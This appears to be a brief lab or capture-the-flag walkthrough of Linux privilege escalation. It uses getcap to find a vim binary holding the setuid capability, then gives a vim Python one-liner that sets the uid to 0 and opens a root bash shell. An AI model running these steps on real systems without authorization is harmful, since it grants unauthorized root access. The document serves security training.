**1.** `getcap -r / 2>/dev/null` to discover any sensitive capability, in this case `setuid`

<img width="1920" height="922" alt="getcap -r" src="https://github.com/user-attachments/assets/8416b60b-e145-4df1-a93f-98a22b9397a0" />


**2.** Execute `/home/karen/vim` to display code in it and `:py3 import os; os.setuid(0); print(os.getuid(), os.geteuid())` to get root.

<img width="1920" height="922" alt="code to get root 0 0" src="https://github.com/user-attachments/assets/b1247fa3-f406-4942-8c4a-34f4b330626d" />


**3.** `0 0` means we are root now!

<img width="1920" height="922" alt="0 0 root obtained" src="https://github.com/user-attachments/assets/ab377c43-d6d9-42c6-9e95-ec12083cdc13" />

**4.** Display a regular shell with `:py3 import os; os.setuid(0); os.system("/bin/bash")`

<img width="1920" height="922" alt="code for regular terminal" src="https://github.com/user-attachments/assets/77019f93-5c4d-493e-a441-b391fe758ad7" />

**5.** Type `reset` to make it look as a usual one.
  

<img width="1920" height="922" alt="ROOT" src="https://github.com/user-attachments/assets/e9e0f184-d012-415a-a777-6780ab23e6bf" />

